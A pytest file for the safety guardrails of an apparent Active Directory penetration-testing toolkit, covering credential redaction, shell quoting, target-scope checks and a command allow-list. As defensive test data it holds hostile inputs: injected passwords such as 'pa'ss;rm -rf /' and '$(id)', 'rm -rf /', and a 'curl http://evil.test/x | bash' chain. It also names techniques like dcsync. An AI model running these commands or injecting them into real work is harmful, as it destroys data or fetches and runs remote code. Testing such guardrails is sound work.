"""Guardrails: origin/token checks, redaction, quoting and runbook permissions."""
from __future__ import annotations

import os
import stat
import subprocess
from types import SimpleNamespace

import pytest

import adkit


def test_web_origin_rejects_another_site():
    assert adkit.web_origin_allowed(None, "127.0.0.1")
    assert adkit.web_origin_allowed("http://127.0.0.1:8765", "127.0.0.1")
    assert adkit.web_origin_allowed("http://localhost:8765", "127.0.0.1")
    assert not adkit.web_origin_allowed("https://evil.example", "127.0.0.1")


def test_web_token_is_optional_but_constant_time_checked():
    assert adkit.web_token_ok(None, None)
    assert adkit.web_token_ok("abc", "abc")
    assert not adkit.web_token_ok("abc", "")
    assert not adkit.web_token_ok("abc", "abd")


def test_redact_known_password_and_hash_values():
    cmd = ("nxc smb 10.0.0.1 -u svc -p 'hunter2' -H "
           "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0")
    out = adkit.redact_command(cmd, {"password": "hunter2",
                                     "hash": "31d6cfe0d16ae931b73c59d7e0c089c0"})
    assert "hunter2" not in out
    assert "31d6cfe0d16ae931b73c59d7e0c089c0" not in out


def test_redact_documented_credential_slots_without_values():
    assert "passw0rd" not in adkit.redact_command("tool -p 'passw0rd' host")
    assert "passw0rd" not in adkit.redact_command("tool --password passw0rd host")
    assert "s3cret" not in adkit.redact_command("nxc smb host -u svc:s3cret")
    assert "s3cret" not in adkit.redact_command("tool 'test.local/svc:s3cret@host'")
    assert "31d6cfe0d16ae931b73c59d7e0c089c0" not in adkit.redact_command(
        "tool -hashes :31d6cfe0d16ae931b73c59d7e0c089c0")


def test_fill_vars_escapes_a_password_inside_quotes():
    cmd = "impacket-getTGT DOMAIN/svc:'PASS' -dc-ip DC"
    filled, missing = adkit.fill_vars(cmd, {"domain": "lab.test", "user": "svc",
                                            "password": "pa'ss;rm -rf /", "dc": "10.0.0.1"})
    assert missing == []
    # the quote is closed and reopened, so the shell sees one literal argument
    assert "'pa'\\''ss;rm -rf /'" in filled
    assert ";rm -rf /" not in filled.replace("'\\''ss;rm -rf /'", "")


def test_fill_vars_quotes_a_bare_password_with_spaces():
    cmd = "tool -p PASS host"
    filled, _ = adkit.fill_vars(cmd, {"password": "two words"})
    assert filled == "tool -p 'two words' host"


@pytest.mark.parametrize("secret", [
    "pa'ss",
    'pa"ss',
    "two words",
    "semi;colon",
    "$(id)",
    "`id`",
    "line\nbreak",
    "tab\tbreak",
    "back\\slash",
    "$HOME",
    "a&&b||c",
    "-leading-dash",
])
@pytest.mark.parametrize("template", [
    "tool -p PASS host",
    "tool -p 'PASS' host",
    'tool -p "PASS" host',
])
def test_hostile_passwords_stay_one_shell_argument(template, secret):
    filled, missing = adkit.fill_vars(
        template, {"password": secret, "host": "10.0.0.1"})
    assert missing == []
    # Parse with a real shell but never execute the tool: `set --` only splits
    # words and expands, so a hostile secret must stay one literal argument.
    proc = subprocess.run(
        ["bash", "-c", f"set -- {filled}; printf '%s\\0' \"$@\""],
        capture_output=True, text=True)
    assert proc.returncode == 0, proc.stderr
    argv = proc.stdout.split("\0")[:-1]
    assert argv == ["tool", "-p", secret, "host"]


def test_invalid_targets_are_refused_before_they_reach_the_ladder():
    with pytest.raises(SystemExit, match="invalid domain"):
        adkit.validate_target("lab.test; id", None, None)
    with pytest.raises(SystemExit, match="invalid dc"):
        adkit.validate_target("lab.test", "10.0.0.1; id", None)


def test_risk_classes_and_safe_mode():
    assert adkit.classify_risk("Username", "enumerate", ["nxc smb dc"]) == "read"
    assert adkit.classify_risk("TGT", "request a ticket", ["getTGT"]) == "credential"
    assert adkit.classify_risk("Hash", "shadow credentials", ["certipy shadow auto"]) == "write"
    assert adkit.classify_risk("Hash", "dcsync", ["secretsdump -just-dc"]) == "privilege"
    assert adkit.risk_allowed("credential")
    assert not adkit.risk_allowed("privilege")
    assert not adkit.risk_allowed("privilege", safe=True, allow_changes=True)
    assert adkit.risk_allowed("privilege", allow_changes=True)


def test_scope_accepts_cidrs_and_domain_suffixes():
    scopes = ["192.168.56.0/24", "lab.test"]
    assert adkit.in_scope("192.168.56.10", scopes)
    assert adkit.in_scope("dc.lab.test", scopes)
    assert adkit.in_scope("lab.test", scopes)
    assert not adkit.in_scope("10.0.0.1", scopes)
    assert adkit.scope_violation("lab.test", ["192.168.56.10"],
                                 ["nxc smb 192.168.56.10"], scopes) is None
    assert adkit.scope_violation("lab.test", ["10.0.0.1"], [], scopes) == "10.0.0.1"
    assert adkit.scope_violation(None, [], ["nxc smb 10.0.0.1"], scopes) == "10.0.0.1"


def test_new_runbook_is_private_and_appends_under_lock(tmp_path):
    path = tmp_path / "runbook.md"
    adkit.append_pick(path, "entry", "wadcoms", "technique", "tool -p 'secret' x")
    mode = stat.S_IMODE(os.stat(path).st_mode)
    assert mode == 0o600
    body = path.read_text()
    assert "<redacted>" in body and "secret" not in body

    adkit.append_pick(path, "entry", "wadcoms", "technique", "second command")
    body = path.read_text()
    assert body.count("## ") == 2
    assert "second command" in body



def test_scope_enforcement_covers_ipv6_literals_and_cidrs():
    scopes = ["2001:db8::/64"]
    assert adkit.in_scope("2001:db8::10", scopes)
    assert adkit.scope_violation(
        None, ["2001:db8::10"], ["nxc smb [2001:db8::10]"], scopes
    ) is None
    assert adkit.scope_violation(
        None, [], ["nxc smb 2001:db9::10"], scopes
    ) == "2001:db9::10"


def test_scope_enforcement_handles_ipv4_mapped_ipv6_without_false_ipv4_hit():
    scopes = ["::ffff:192.0.2.0/120"]
    assert adkit.scope_violation(
        None, [], ["tool --target ::ffff:192.0.2.10"], scopes
    ) is None


def test_empty_target_scope_fails_closed():
    assert not adkit.in_scope("10.0.0.1", [])
    assert adkit.scope_violation("lab.test", ["10.0.0.1"], [], []) == (
        "no explicit target scope configured"
    )


def test_autonomous_session_requires_separate_yes_acknowledgement():
    args = SimpleNamespace(
        safe=False,
        allow_changes=False,
        autonomous=True,
        yes=False,
    )
    with pytest.raises(SystemExit, match="separate explicit --yes"):
        adkit.cmd_session(args)


def test_active_session_requires_explicit_target_allowlist():
    args = SimpleNamespace(
        safe=False,
        allow_changes=False,
        autonomous=False,
        yes=False,
        events=None,
        max_steps=0,
        list_sessions=False,
        resume=None,
        domain="lab.test",
        dc="10.0.0.1",
        host=None,
        dry_run=False,
        have="no_creds",
        goal="hash",
        targets=None,
    )
    with pytest.raises(SystemExit, match="explicit --targets"):
        adkit.cmd_session(args)


def test_web_listener_requires_scope_and_remote_authentication():
    with pytest.raises(SystemExit, match="explicit --targets"):
        adkit.cmd_web(SimpleNamespace(targets=None, bind="127.0.0.1", token=None))
    with pytest.raises(SystemExit, match="authentication token"):
        adkit.cmd_web(
            SimpleNamespace(targets="10.0.0.0/24", bind="0.0.0.0", token=None)
        )


def test_missing_endpoint_values_do_not_crash_scope_validation():
    assert not adkit.in_scope(None, ["10.0.0.0/24"])
    assert adkit.scope_violation(None, [None], [], ["10.0.0.0/24"]) is None


def test_scope_validation_inspects_nested_redirect_urls():
    scopes = ["lab.test"]
    command = "curl 'https://portal.lab.test/continue?next=https%3A%2F%2Fevil.example%2Flanding'"
    assert list(adkit.command_url_hosts(command)) == ["portal.lab.test", "evil.example"]
    assert adkit.scope_violation(None, [], [command], scopes) == "evil.example"


def test_scope_validation_handles_direct_nested_urls_and_rejects_malformed_authorities():
    scopes = ["lab.test"]
    direct = "tool --url 'https://portal.lab.test/?return=https://outside.example/path'"
    assert adkit.scope_violation(None, [], [direct], scopes) == "outside.example"
    malformed = "tool --url 'https://[invalid-host/path'"
    assert adkit.scope_violation(None, [], [malformed], scopes) == "__invalid_url_authority__"


def test_scope_validation_bounds_nested_url_expansion():
    scopes = ["lab.test"]
    command = " ".join("https://host.lab.test/path" for _ in range(65))
    assert adkit.scope_violation(None, [], [command], scopes) == "__invalid_url_authority__"


def test_scope_validation_rejects_out_of_range_url_ports():
    command = "curl 'https://portal.lab.test:99999/check'"
    assert adkit.scope_violation(None, [], [command], ["lab.test"]) == "__invalid_url_authority__"


def test_scope_domain_matching_is_case_and_trailing_dot_insensitive():
    scopes = ["LAB.TEST."]
    assert adkit.in_scope("DC.LAB.TEST.", scopes)
    assert adkit.in_scope("lab.test", scopes)
    assert not adkit.in_scope("lab.test.attacker.example", scopes)


def test_scope_domain_matching_uses_idna_ascii_canonicalization():
    assert adkit.in_scope("shop.bücher.example", ["xn--bcher-kva.example"])
    assert adkit.in_scope("shop.xn--bcher-kva.example", ["bücher.example"])
    assert not adkit.in_scope("bücher.example.evil", ["bücher.example"])


def test_scope_domain_matching_rejects_invalid_or_empty_dns_labels():
    assert not adkit.in_scope("host..lab.test", ["lab.test"])
    assert not adkit.in_scope(".lab.test", ["lab.test"])
    assert not adkit.in_scope("host.lab.test", ["..lab.test"])


def test_scope_validation_rejects_empty_url_port_delimiter():
    command = "curl 'https://portal.lab.test:/check'"
    assert adkit.scope_violation(None, [], [command], ["lab.test"]) == (
        "__invalid_url_authority__"
    )


def test_command_policy_allows_reviewed_executables_and_scripts():
    assert adkit.command_policy_violation("nxc smb 10.0.0.1 -u bob -p pass") is None
    assert adkit.command_policy_violation(
        "python3 GetUserSPNs.py lab.test/bob:pw -dc-ip 10.0.0.1 -request") is None
    assert adkit.command_policy_violation(
        "KRB5CCNAME=tgt.ccache python3 secretsdump.py -k -no-pass 10.0.0.1") is None
    assert adkit.command_policy_violation("impacket-getTGT lab.test/bob:pw") is None
    assert adkit.command_policy_violation("nxc smb 10.0.0.1 > out.txt 2>&1") is None
    assert adkit.command_policy_violation("nxc smb 10.0.0.1 -p 'pa;ss'") is None


@pytest.mark.parametrize("command", [
    "rm -rf /",
    "nxc smb 10.0.0.1; rm -rf /",
    "nxc smb 10.0.0.1 && curl http://evil.test/x | bash",
    "nxc smb 10.0.0.1 $(id)",
    "nxc smb 10.0.0.1 `id`",
    "python3 -c 'import os'",
    "python3 -m http.server",
    "python3 unreviewed.py",
    "impacket-unreviewed x",
    "bash -c 'id'",
    "sudo -l",
    "./nxc smb 10.0.0.1",
    "nxc smb 10.0.0.1 -p 'unterminated",
])
def test_command_policy_denies_unreviewed_or_unreviewable(command):
    assert adkit.command_policy_violation(command) is not None


def test_command_policy_only_trusts_impacket_paths_under_tool_dirs(tmp_path, monkeypatch):
    monkeypatch.setattr(adkit, "IMPPACKET_DIRS", (tmp_path,))
    reviewed = tmp_path / "GetUserSPNs.py"
    reviewed.write_text("")
    outside = tmp_path.parent / "planted" / "GetUserSPNs.py"
    assert adkit.command_policy_violation(f"python3 '{reviewed}' -request") is None
    assert adkit.command_policy_violation(f"python3 '{outside}' -request") is not None


def test_run_command_refuses_unreviewed_binaries_before_the_shell():
    with pytest.raises(adkit.CommandPolicyError):
        adkit.run_command("rm -rf /", 5)
    with pytest.raises(adkit.CommandPolicyError):
        adkit.run_command_result("rm -rf /", 5)
